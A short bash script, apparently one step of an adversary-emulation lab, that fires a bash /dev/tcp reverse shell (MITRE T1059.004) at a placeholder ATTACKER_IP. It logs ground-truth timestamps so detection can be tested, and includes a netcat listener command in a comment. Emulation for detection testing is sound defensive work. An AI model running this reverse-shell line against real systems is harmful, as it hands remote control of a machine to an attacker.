#!/usr/bin/env bash
# T1059.004 - reverse shell kiểu bash /dev/tcp tới listener (mặc định cục bộ, cổng 4444)
# Với VM tấn công riêng: trên VM đó chạy  nc -lvnp 4444 ; ở đây đặt ATTACKER_IP=<IP>.
. "$(dirname "$0")/common.sh"; require_lab
PORT="${PORT:-4444}"
if [[ "$ATTACKER_IP" == "127.0.0.1" ]]; then
    python3 - "$PORT" <<'PY' &
import socket, sys, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", int(sys.argv[1]))); s.listen(1); s.settimeout(15)
try:
    c, _ = s.accept(); time.sleep(2); c.close()
except OSError:
    pass
PY
    LPID=$!
    sleep 1
fi
step T1059.004 "bash -i >& /dev/tcp/${ATTACKER_IP}/${PORT}"
t0=$(now)
timeout 5 bash -c "bash -i >& /dev/tcp/${ATTACKER_IP}/${PORT} 0>&1" </dev/null >/dev/null 2>&1
gt T1059.004 reverse_shell "$t0" "$(now)"
[[ -n "${LPID:-}" ]] && kill "$LPID" 2>/dev/null
exit 0
